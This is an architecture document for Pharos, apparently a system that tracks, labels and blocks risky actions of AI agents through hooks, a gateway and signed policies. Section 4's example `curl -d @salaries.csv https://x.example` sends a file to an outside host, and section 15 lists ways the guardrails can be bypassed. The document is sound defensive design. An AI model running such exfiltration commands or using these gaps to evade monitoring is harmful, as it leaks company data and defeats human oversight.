# Pharos Architecture

How Pharos is put together. Exact field names live in [contracts.md](contracts.md). Facts about other companies' agents live in [connectors.md](connectors.md). Reasons for choices live in [decisions.md](decisions.md). Build order and status live in [plan.md](plan.md). Measured speeds live in `docs/benchmarks/`.

> **Status: design.** A component exists only if its module is marked Done in [plan.md](plan.md).

## 1. What the system must do

| Need | Meaning in practice |
|---|---|
| Track | Link one person's request to every action the agent took and to each outcome |
| Detect | Find risky actions, private data, malicious instructions and dangerous sequences |
| Control | Allow, rewrite, ask for approval or block before the action runs, where the agent allows it |
| Guide | Explain each stop in plain words and offer a safe next step |
| Work with many agents | Every vendor feeds one event format, one policy set and one dashboard |

Out of scope: running agents, training general language models, replacing a sandbox, scoring employees' work.

## 2. The big picture

```
 EMPLOYEE'S MACHINE                              COMPANY SERVER (self-hosted)
+----------------------------------------+      +--------------------------------------------+
|  Agent (Claude Code, Codex, ...)       |      |  Control API          (Python)             |
|     |  hook, MCP call or SDK call      |      |    policies, approvals, sessions, users    |
|     v                                  |      |        |                                   |
|  pharos-edge            (Go)           |      |        v                                   |
|    connector                           |      |  PostgreSQL     settings, approvals        |
|      -> decision engine                |events|  NATS JetStream event queue                |
|      -> session labels                 |=====>|  ClickHouse     event history              |
|      -> local event buffer             |      |  Object store   encrypted evidence         |
|                                        |<=====|                                            |
|                                        |signed|  Detector service     (Python)             |
|                                        |policy|    code, secrets, personal data, models    |
|                                        |      |  Workers              (Python)             |
|                                        |----->|    session story, sequences, intent        |
|                                        |detect|        |                                   |
+----------------------------------------+      |        v                                   |
                                                |  Dashboard            (Next.js)            |
 VENDOR CLOUDS                                  |                                            |
  Claude Enterprise, Copilot Studio  ---------> |  pharos-decision      (Go)                 |
  (webhooks, need a public HTTPS address)       |    the same decision engine as the edge    |
                                                +--------------------------------------------+
```

## 3. Components

| Component | Folder | Language | Does | Does not | Module |
|---|---|---|---|---|---|
| Contracts | `contracts/` | JSON Schema | Defines every shared message, with example files | Contain logic | M2 |
| Policies | `policies/` | Cedar | Cedar schema and starter policy templates | Hold customer policies | M3 |
| Decision engine | `guard/internal/decision` | Go | Turns one action into one verdict | Call vendors directly | M3, M4 |
| `pharos-edge` | `guard/cmd/pharos-edge` | Go | Runs on each machine: connectors, decisions, session labels, event buffer | Accept connections from other machines | M4 |
| Connectors | `guard/internal/connectors/<agent>` | Go | Translate one vendor's format to and from Pharos contracts | Make decisions | M5 onwards |
| MCP gateway | `guard/internal/mcpgateway` | Go | Sits between an agent and its MCP servers | See built-in tools or prompts | M7 |
| Python SDK | `sdk/python/` | Python | Protects functions in agents a company builds, and whole LangChain agents | Decide locally | M8 |
| Control API | `server/src/pharos_server/api` | Python | Policies, approvals, sessions, users, event intake | Decide verdicts | M9 |
| Detector service | `server/src/pharos_server/detect` | Python | Returns findings about content | Decide verdicts | M13 onwards |
| Workers | `server/src/pharos_server/workers` | Python | Session story, sequence checks, intent, baselines | Block anything directly | M9, M15, M31 |
| Dashboard | `dashboard/` | TypeScript | Screens for every role | Talk to databases directly | M10 |
| `pharos-decision` | `guard/cmd/pharos-decision` | Go | Same engine on the server: checks new policies, tests them on past events, and answers vendor clouds on an address of its own (D-076) | Run on employee machines | M9, M22, M23 |
| Test company | `testbed/` | Python | Fake people, files, email and sites for safe testing | Contain real data | M12 |
| Deployment | `deploy/` | Compose, Helm | Starts everything | Hold secrets | M9, M30 |

### The one rule that keeps this simple

**Only the Go decision engine makes verdicts.** Python services return *findings* ("this text holds a bank account number, confidence 0.93"). The engine combines findings, labels and policy into a verdict. When Python code needs to check or test a policy, it asks `pharos-decision`. So a policy cannot mean one thing on a laptop and another on the server. See decision D-003.

## 4. The fast path: one action, step by step

Example: the agent wants to run a shell command.

1. **Hook fires.** Before the tool runs, the agent starts the small command `pharos-edge hook <connector>`, which passes the message to the running edge.
2. **Connector translates** the vendor's message into a Pharos action. Unknown fields are ignored. A missing required field is an error, handled in section 7.
3. **Effects are found.** The analyser lists what the action would really do. `curl -d @salaries.csv https://x.example` has two effects: `read` the file and `send_external` to the site.
4. **Labels are collected**: the session's labels, such as `untrusted_content`, plus the labels of everything this action itself reads.
5. **Local detectors run**: secret patterns, protected paths, unknown domains.
6. **Remote detectors run only if needed**, with a 250 ms limit. They are needed when the action contains code or text the local checks cannot judge.
7. **Policy runs once per effect.** The strictest result wins.
8. **Connector answers** in the vendor's format. If the vendor cannot do what was decided, the fallback in section 6 applies.
9. **An event is written** to the local buffer, then sent to the server in the background. Sending never delays the answer.
10. **Labels are added** to the session. What an allowed action is known to read counts at once, so a lost second message cannot hide it.
11. **After the tool runs**, a second event records the outcome and adds labels for whatever the result holds.

### Time budget

| Step | Target, 95th percentile |
|---|---|
| Whole decision using only local checks | 50 ms |
| Whole decision with a remote detector | 300 ms |
| Remote detector timeout | 250 ms |

These are goals, counted inside the edge. An agent also has to start the hook command, before and after each tool call. Real numbers are in `docs/benchmarks/`: for the [policy engine](benchmarks/policy-engine.md), a [whole decision with local checks](benchmarks/edge.md) and the [hook command](benchmarks/hook.md).

### After a tool has answered

With a server, the edge also asks a small model if the answer seems to give orders to the agent. The agent goes on at once. A later risky action of the same session waits up to 250 ms when this question is still open. After such a text, risky actions need a yes of the person (D-057).

### How results combine

From strictest to loosest:

1. `deny`, no approval possible
2. `deny`, approval possible
3. `transform`
4. `allow` with a notice
5. `allow`

If two results tie, all their policy IDs are recorded, and the message comes from the policy with the lowest ID in alphabetical order, so results are repeatable. If they need approval from different groups, every group must approve.

## 5. Sessions and labels

A **session** is one conversation or task with one agent.

**One owner.** Each session's labels are kept in exactly one place:

- Agents on a machine: `pharos-edge` on that machine.
- Vendor cloud agents: `pharos-decision` on the server.

The dashboard shows a copy built from events and is never used for decisions.

**Where the session ID comes from:**

| Connector | Session |
|---|---|
| Claude Code, Codex | The `session_id` in the hook message |
| MCP gateway over stdio | One gateway process is one session |
| MCP gateway over HTTP | Requests with the same agent token, until 30 minutes pass without one |
| Python SDK | The `guard.session()` block in the developer's code |
| LangChain | The `thread_id` of the conversation. Without one, the `guard.session()` block |
| Vendor clouds | The session or conversation ID in the vendor's message |

An agent is protected by hooks or by the gateway, not both. Otherwise one tool call would be judged and recorded twice (D-018).

### Labels

| Label | Added when the agent reads |
|---|---|
| `confidential` | A file, table or tool result marked confidential by a path or tool rule |
| `personal_data` | Content where the personal data detector fires |
| `secret` | Content where the secret detector fires |
| `untrusted_content` | Anything from outside the company: web pages, outside email, unknown MCP servers |

### Label rules

1. Labels are only added during a session, never removed. A new session starts with none.
2. A sub-agent starts with its parent's labels. So does a copy of a conversation ([contracts.md](contracts.md#5-labels)).
3. The labels of a sub-agent count for its parent at once. The message that a sub-agent is done can come early or get lost.
4. An approval allows one exact action. It does not remove a label.
5. If the engine cannot tell where content came from, it adds `untrusted_content`. That includes the output of every program whose behaviour Pharos cannot see.
6. The person's own message counts as something the agent reads. A password in it adds `secret`. It never adds `untrusted_content`.

### Built-in sequence rules

| Session has | Next effect | Result |
|---|---|---|
| `confidential`, `personal_data` or `secret` | `send_external` | Ask for approval |
| One of those **and** `untrusted_content` | `send_external` | Block |
| `untrusted_content` | `delete`, `change_permissions`, `install_package`, `spend` or `change_persistence` | Ask the person at the keyboard to confirm |
| Many deletes in the last minutes | `delete` | Ask the person at the keyboard to confirm |

Two narrow exceptions exist (D-058): a delete or an install that the person asked for by its exact name, and data that only goes back to the one it is about.

They ship as ordinary Cedar policies, so a company can read and adjust them.

## 6. When a vendor cannot do what was decided

Every connector declares ten abilities, listed in [contracts.md](contracts.md) section 10. The engine picks the closest safe option:

| Decided | If the vendor cannot | Recorded as |
|---|---|---|
| `transform` | Deny, and give the person a cleaned version | `downgraded` |
| `deny`, the person may confirm (`self`) | Deny with an approval link that the person opens and confirms | `downgraded` |
| `deny`, someone else must approve | Deny with an approval link. The same action works after approval | `enforced` |
| `deny` | Raise an alert at once | `not_enforceable` |

**Pharos never grants.** When the verdict is `allow`, the connector stays silent so the agent's own permission prompts still run (D-019).

### Protection level shown for each agent

| Level | Meaning |
|---|---|
| `protected` | Can block every tool call the agent makes, blocks if Pharos fails, and users cannot switch it off |
| `partly_protected` | Can block, but at least one of those three is not true |
| `monitor_only` | Cannot block |

The exact rule is in [contracts.md](contracts.md) section 10, and the facts are in [connectors.md](connectors.md). Never raise a level by hand.

## 7. When something breaks

| Failure | What happens |
|---|---|
| `pharos-edge` is not running | The hook command applies the risk rule below by itself, and marks the session when it reads something, so that this still counts later. If even that command cannot start, the agent's own failure setting applies, so connectors install with the strict setting wherever one exists. `pharos-edge autostart on` starts it at each sign-in, and systemd and launchd start it again after an error. Windows does not |
| Server unreachable | Edge keeps deciding with its last signed policies and buffers events, encrypted |
| Remote detector slow or down | Decide without it, set `degraded: true`, and use the risk rule below |
| The model that looks for orders is slow, down or not installed | Go on without its warning. It is no reason for `degraded` (D-057) |
| A policy fails while running | Deny without approval, and raise an alert. Cedar skips a failing policy and carries on, so the engine must check for errors itself |
| Vendor message cannot be understood | Treat as high risk |
| Event buffer full | Keep deciding, drop the oldest events that were allowed, never drop a deny, and raise an alert |
| Policy bundle has a bad signature or older version | Reject it, keep the current one, raise an alert |

**Risk rule when degraded:** `read` and `fetch_external` are allowed with a notice. Every other effect is denied. It cannot be approved, because a part of the check is missing.

## 8. The slow path

Workers read events from the queue and do work that needs the whole session:

| Worker | Output | Module |
|---|---|---|
| Session builder | The session story shown on the dashboard | M9 |
| Sequence checker, a part of the store worker (D-054) | Incidents for patterns spread over many steps | M15 |
| Intent checker | Score for "does this action serve the request?" | M31 |
| Cleaner, a program of its own (D-069) | Nothing old. It also deletes the data of a person after an approved request | M21 |
| Baselines | Unusual behaviour for an agent or team | M32 |

A worker cannot stop an action that already ran. It can open an incident or tell the session's owner to treat the next action more strictly.

## 9. Where data lives

| Store | Holds | Never holds |
|---|---|---|
| PostgreSQL | Tenants, users, devices, connectors, sessions, policies, approvals, incidents, access log, requests to delete data | Event history |
| ClickHouse | Events with redacted previews | Full prompts, secrets |
| NATS JetStream | Events waiting to be processed | Long-term data |
| Object store | Full content for incidents, encrypted | Anything not linked to an incident |
| Edge local database | Unsent events, session labels, marks on files, current policies. Full content for at most 72 hours when a company switched evidence on, encrypted | Full content otherwise, after the decision is made |

Every record carries `tenant_id`, and every query must filter on it.

## 10. Identity

| Question | Answer |
|---|---|
| Which person? | They sign in once when the device is enrolled, through the company's login (OpenID Connect) |
| Which machine? | Each device gets its own key at enrolment and signs its event batches |
| Which agent? | Reported by the connector: vendor and product, plus the version if the vendor sends it |
| Before M9 exists? | Edge runs in **standalone mode**: local policies, local events, user name from the operating system |

Standalone mode stays supported. It is how Stage 1 is tested and how one developer can use Pharos alone.

## 11. Policy delivery

The first policies come from a folder: an operator runs the publish command, and steps 3 and 4 follow. After that, changes are made in the dashboard (D-073).

1. An admin fills in a form or writes Cedar text, and saves a draft. The Control API asks `pharos-decision` if the text can be used. The draft is tested on past events, where `pharos-decision` decides the recorded questions again.
2. A second person, from the admins or the security team, reads what is different and publishes or refuses it. The database refuses a bundle without this person.
3. The Control API builds a **bundle**, gives it the next version number and signs it with Ed25519.
4. Each edge downloads it, checks the signature and version, then switches over in one step.

Version numbers only go up. Rolling back means publishing the old content under a new number, so an attacker cannot replay an old weak bundle.

## 12. Trust boundaries

| From | To | Trusted? | Protection |
|---|---|---|---|
| Agent and its content | Edge | No | Parse strictly, set size limits, never execute it |
| Other programs on the machine | Edge | No | Listen on `127.0.0.1` only, require a local token |
| Edge | Server | Partly | TLS, device key, signed batches |
| Vendor cloud | `pharos-decision` | Partly | Vendor signature or token check, replay window |
| MCP server | Gateway | No | Its tool hints are ignored, and changed tools are hidden until an admin accepts them |
| Logged content | Dashboard | No | Escape everything, no raw HTML |
| Logged content | Any language model | No | The model gets no tools and cannot change a verdict |

An administrator of the machine can always remove local software. Pharos detects that through a missing heartbeat, but cannot prevent it.

## 13. Folder layout

```
pharos/
  README.md
  blueprint.md            vision and research
  DESIGN.md               dashboard design, written at the start of M10
  docs/                   this folder
  contracts/              JSON Schemas, their versions, example messages and shared test values
  policies/               Cedar schema and templates
  guard/                  Go: decision engine, edge, connectors, MCP gateway
    cmd/pharos-edge/
    cmd/pharos-decision/
    internal/
  server/                 Python: API, detectors, workers
    src/pharos_server/
    tests/
  sdk/python/             Python SDK and LangChain middleware
    src/pharos_guard/
    tests/
  dashboard/              Next.js
  testbed/                the pretend company
  deploy/                 Compose files, Helm chart
  scripts/                the check script and small developer tools
  .github/                automatic checks on every push
```

Do not add a new top-level folder without a decision in [decisions.md](decisions.md).

## 14. Ways to run it

| Shape | For | Parts |
|---|---|---|
| Standalone | One developer, Stage 1 tests | `pharos-edge` only |
| Development | Building Pharos | The services in Docker Compose, with two pretend companies. The programs of Pharos run directly (`scripts/dev.py serve`) or as images (`scripts/dev.py images`) |
| Company | Real use | Helm on Kubernetes, two or more copies of each service |

## 15. Limits to state openly

- Hooks and gateways are guardrails and can be bypassed. Agents still need limited permissions and a sandbox.
- Tools that run inside a vendor's own cloud may never reach Pharos.
- An administrator of the machine can remove Pharos. It is noticed, not prevented.
- A person can switch off hooks that they installed for themselves, and so can the settings of a project that they open. Only an installation by an administrator is meant to resist that, and it was not tried on a real machine yet (F-12).
- Personal devices and personal accounts are invisible unless enrolled.
- Personal data and prompt-injection detectors make mistakes in both directions.
- The command analyser reads text and never runs it. It knows common commands and their usual options. A program that it does not know is marked `partial`, and the built-in policies let it run.
- A search through many files gets the label of a private file only after it ran, from the names in its output. One command that searches a folder and sends the result away is not stopped when only a rule such as `**/hr/**` protects a file in it. A rule with a fixed start, such as `C:/company/hr/**`, does stop it.
- Pharos marks the copies that it can see. A copy that a script makes, or one outside of an agent, has no label. The session keeps its label, so sending something later is still stopped.
